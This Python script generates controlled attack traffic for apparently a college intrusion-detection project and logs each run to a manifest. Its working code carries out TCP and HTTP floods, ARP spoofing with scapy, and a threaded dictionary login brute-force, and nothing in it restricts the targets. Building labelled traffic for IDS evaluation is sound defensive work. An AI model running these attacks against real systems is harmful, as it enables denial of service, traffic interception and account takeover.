import argparse
import json
import queue
import random
import socket
import threading
import time
from datetime import datetime
from pathlib import Path
from urllib import error, request


def iso_now():
    return datetime.now().isoformat(timespec="seconds")


def default_manifest_path(scenario, run_id):
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    suffix = run_id or timestamp
    return Path("telemetry") / "run_manifests" / f"{scenario}_{suffix}.json"


def write_json(path, payload):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(payload, indent=2), encoding="utf-8")


def append_jsonl(path, payload):
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(payload) + "\n")


def add_common_arguments(parser):
    parser.add_argument("--run-id", default="", help="Optional experiment identifier.")
    parser.add_argument(
        "--event-log",
        type=Path,
        default=Path("traffic_logs") / "attack_runner.jsonl",
        help="JSONL file used to record attack start and stop events.",
    )
    parser.add_argument(
        "--manifest-file",
        type=Path,
        default=None,
        help="Optional explicit path for the generated manifest JSON.",
    )


def parse_args():
    parser = argparse.ArgumentParser(
        description=(
            "Run controlled attack traffic that maps to the current IDS labels "
            "and writes a manifest for later evaluation."
        )
    )
    subparsers = parser.add_subparsers(dest="scenario", required=True)

    tcp_parser = subparsers.add_parser("tcp_flood", help="Open many TCP connections to a target.")
    add_common_arguments(tcp_parser)
    tcp_parser.add_argument("--host", required=True, help="Target host or IP.")
    tcp_parser.add_argument("--port", type=int, required=True, help="Target TCP port.")
    tcp_parser.add_argument("--workers", type=int, default=12, help="Worker threads.")
    tcp_parser.add_argument("--duration", type=float, default=15.0, help="Attack duration in seconds.")
    tcp_parser.add_argument("--payload-size", type=int, default=128, help="Bytes sent after connect.")
    tcp_parser.add_argument("--connect-timeout", type=float, default=1.0, help="Socket timeout.")
    tcp_parser.set_defaults(handler=run_tcp_flood)

    http_parser = subparsers.add_parser("http_flood", help="Repeatedly request an HTTP endpoint.")
    add_common_arguments(http_parser)
    http_parser.add_argument("--url", required=True, help="Target URL.")
    http_parser.add_argument("--workers", type=int, default=10, help="Worker threads.")
    http_parser.add_argument("--duration", type=float, default=15.0, help="Attack duration in seconds.")
    http_parser.add_argument("--timeout", type=float, default=3.0, help="HTTP timeout in seconds.")
    http_parser.add_argument("--method", default="GET", choices=["GET", "POST"], help="Request method.")
    http_parser.set_defaults(handler=run_http_flood)

    arp_parser = subparsers.add_parser("arp_spoofing", help="Send forged ARP replies on the lab LAN.")
    add_common_arguments(arp_parser)
    arp_parser.add_argument("--interface", required=True, help="Interface to send packets on.")
    arp_parser.add_argument("--victim-ip", required=True, help="Victim IP address.")
    arp_parser.add_argument("--spoof-ip", required=True, help="IP to impersonate.")
    arp_parser.add_argument("--victim-mac", default="ff:ff:ff:ff:ff:ff", help="Victim MAC or broadcast.")
    arp_parser.add_argument("--src-mac", default="", help="Optional source MAC to use.")
    arp_parser.add_argument("--count", type=int, default=50, help="Number of ARP replies to send.")
    arp_parser.add_argument("--interval", type=float, default=0.2, help="Seconds between packets.")
    arp_parser.set_defaults(handler=run_arp_spoofing)

    brute_parser = subparsers.add_parser(
        "dictionary_bruteforce",
        help="Repeatedly submit login guesses to a lab login endpoint.",
    )
    add_common_arguments(brute_parser)
    brute_parser.add_argument("--url", required=True, help="Target login URL.")
    brute_parser.add_argument("--username", default="labuser", help="Username to test.")
    brute_parser.add_argument(
        "--password",
        action="append",
        default=[],
        help="Candidate password. Can be provided multiple times.",
    )
    brute_parser.add_argument(
        "--password-file",
        type=Path,
        default=None,
        help="Optional file with one password per line.",
    )
    brute_parser.add_argument("--workers", type=int, default=2, help="Worker threads.")
    brute_parser.add_argument("--timeout", type=float, default=3.0, help="HTTP timeout in seconds.")
    brute_parser.add_argument(
        "--stop-on-success",
        action="store_true",
        help="Stop remaining attempts after the first successful login.",
    )
    brute_parser.set_defaults(handler=run_dictionary_bruteforce)

    return parser.parse_args()


def run_tcp_flood(args):
    end_time = time.time() + args.duration
    results = {"attempts": 0, "connections_opened": 0, "errors": 0}
    payload = random.randbytes(max(1, args.payload_size))
    lock = threading.Lock()

    def worker():
        while time.time() < end_time:
            try:
                with socket.create_connection(
                    (args.host, args.port), timeout=args.connect_timeout
                ) as conn:
                    conn.sendall(payload)
                with lock:
                    results["connections_opened"] += 1
                    results["attempts"] += 1
            except Exception:
                with lock:
                    results["errors"] += 1
                    results["attempts"] += 1

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(args.workers)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

    return {
        "target": {"host": args.host, "port": args.port},
        "parameters": {
            "workers": args.workers,
            "duration": args.duration,
            "payload_size": args.payload_size,
        },
        "results": results,
    }


def run_http_flood(args):
    end_time = time.time() + args.duration
    results = {"attempts": 0, "successes": 0, "http_errors": 0, "errors": 0}
    lock = threading.Lock()

    def worker():
        while time.time() < end_time:
            body = None
            headers = {"User-Agent": "CollegeIDS-HTTPFlood/1.0"}
            if args.method == "POST":
                body = json.dumps({"ts": iso_now(), "scenario": "http_flood"}).encode("utf-8")
                headers["Content-Type"] = "application/json"
            req = request.Request(args.url, data=body, method=args.method, headers=headers)
            try:
                with request.urlopen(req, timeout=args.timeout) as response:
                    response.read()
                with lock:
                    results["successes"] += 1
                    results["attempts"] += 1
            except error.HTTPError:
                with lock:
                    results["http_errors"] += 1
                    results["attempts"] += 1
            except Exception:
                with lock:
                    results["errors"] += 1
                    results["attempts"] += 1

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(args.workers)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

    return {
        "target": {"url": args.url},
        "parameters": {
            "workers": args.workers,
            "duration": args.duration,
            "method": args.method,
        },
        "results": results,
    }


def run_arp_spoofing(args):
    from scapy.all import ARP, Ether, sendp

    frame = Ether(dst=args.victim_mac)
    if args.src_mac:
        frame.src = args.src_mac
    packet = frame / ARP(
        op=2,
        psrc=args.spoof_ip,
        pdst=args.victim_ip,
        hwdst=args.victim_mac,
    )
    sendp(packet, iface=args.interface, count=args.count, inter=args.interval, verbose=False)
    return {
        "target": {
            "interface": args.interface,
            "victim_ip": args.victim_ip,
            "victim_mac": args.victim_mac,
            "spoof_ip": args.spoof_ip,
        },
        "parameters": {
            "count": args.count,
            "interval": args.interval,
            "src_mac": args.src_mac,
        },
        "results": {
            "packets_sent": args.count,
        },
    }


def load_passwords(args):
    passwords = list(args.password)
    if args.password_file:
        passwords.extend(
            [
                line.strip()
                for line in args.password_file.read_text(encoding="utf-8").splitlines()
                if line.strip()
            ]
        )
    if not passwords:
        passwords = ["admin", "password", "123456", "labpass123"]
    return passwords


def run_dictionary_bruteforce(args):
    passwords = load_passwords(args)
    work_queue = queue.Queue()
    for password in passwords:
        work_queue.put(password)

    results = {"attempts": 0, "successes": 0, "failures": 0, "errors": 0}
    successful_passwords = []
    lock = threading.Lock()
    stop_event = threading.Event()

    def worker():
        while not stop_event.is_set():
            try:
                password = work_queue.get_nowait()
            except queue.Empty:
                return

            body = json.dumps({"username": args.username, "password": password}).encode("utf-8")
            req = request.Request(
                args.url,
                data=body,
                method="POST",
                headers={
                    "Content-Type": "application/json",
                    "User-Agent": "CollegeIDS-Bruteforce/1.0",
                },
            )

            try:
                with request.urlopen(req, timeout=args.timeout) as response:
                    payload = json.loads(response.read().decode("utf-8") or "{}")
                    success = bool(payload.get("success"))
            except error.HTTPError as exc:
                success = False
                if exc.fp:
                    try:
                        payload = json.loads(exc.read().decode("utf-8") or "{}")
                        success = bool(payload.get("success"))
                    except Exception:
                        success = False
            except Exception:
                with lock:
                    results["errors"] += 1
                    results["attempts"] += 1
                work_queue.task_done()
                continue

            with lock:
                results["attempts"] += 1
                if success:
                    results["successes"] += 1
                    successful_passwords.append(password)
                else:
                    results["failures"] += 1

            if success and args.stop_on_success:
                stop_event.set()

            work_queue.task_done()

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(args.workers)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

    return {
        "target": {"url": args.url, "username": args.username},
        "parameters": {
            "workers": args.workers,
            "password_count": len(passwords),
            "stop_on_success": args.stop_on_success,
        },
        "results": {
            **results,
            "successful_passwords": successful_passwords,
        },
    }


def main():
    args = parse_args()
    run_id = args.run_id or datetime.now().strftime("%Y%m%d_%H%M%S")
    manifest_path = args.manifest_file or default_manifest_path(args.scenario, run_id)
    started_at = iso_now()

    append_jsonl(
        args.event_log,
        {
            "timestamp": started_at,
            "run_id": run_id,
            "scenario": args.scenario,
            "event": "started",
        },
    )

    status = "completed"
    summary = {}
    try:
        summary = args.handler(args)
    except Exception as exc:
        status = "failed"
        summary = {
            "target": {},
            "parameters": {},
            "results": {
                "error": str(exc),
            },
        }
        raise
    finally:
        finished_at = iso_now()
        manifest = {
            "run_id": run_id,
            "scenario": args.scenario,
            "started_at": started_at,
            "finished_at": finished_at,
            "status": status,
            **summary,
        }
        write_json(manifest_path, manifest)
        append_jsonl(
            args.event_log,
            {
                "timestamp": finished_at,
                "run_id": run_id,
                "scenario": args.scenario,
                "event": "finished",
                "status": status,
                "manifest_file": str(manifest_path),
            },
        )
        print(json.dumps(manifest, indent=2))


if __name__ == "__main__":
    main()
